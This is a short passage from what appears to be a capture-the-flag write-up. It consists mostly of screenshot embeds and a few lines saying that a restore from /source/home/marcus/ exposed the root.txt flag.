<figure><img src="../../../.gitbook/assets/{CD5A6CE4-10C7-4C87-AA56-90B2B3119F1F}.png" alt=""><figcaption></figcaption></figure>

Selection of folder **`/source/home/marcus/`** as a source of restoration.

<figure><img src="../../../.gitbook/assets/{AE27CF6D-8AC7-4CF2-BE09-04E27D1C2E4F}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{2243C849-3106-4083-B692-2F0EE5A311B6}.png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

After restoration, we explore the files and discover **`root.txt`**!

<figure><img src="../../../.gitbook/assets/{BB28CC4D-9D4B-43E6-B897-344EE8FD4633}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{75183C58-54A6-43F6-9777-14AD6EFC0473}.png" alt="" width="524"><figcaption></figcaption></figure>
